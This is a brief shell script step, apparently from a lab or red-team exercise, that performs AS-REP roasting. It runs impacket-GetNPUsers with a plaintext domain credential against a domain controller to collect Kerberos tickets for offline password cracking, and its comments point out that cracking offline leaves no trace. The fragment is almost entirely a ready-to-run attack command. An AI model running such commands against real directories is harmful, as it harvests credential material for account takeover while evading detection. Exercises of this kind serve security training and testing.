# Attack 2: AS-REP roasting (T1558.004)
# Rohan's password from attack 1 is enough to ask the directory which accounts get a ticket
# without proving their password. It then takes those tickets. In a real attack, the password
# would now be guessed offline, which leaves no trace.
set -x
impacket-GetNPUsers 'corp.internal/rohan.mehta:Winter@2026' -dc-ip 10.10.10.10 -request
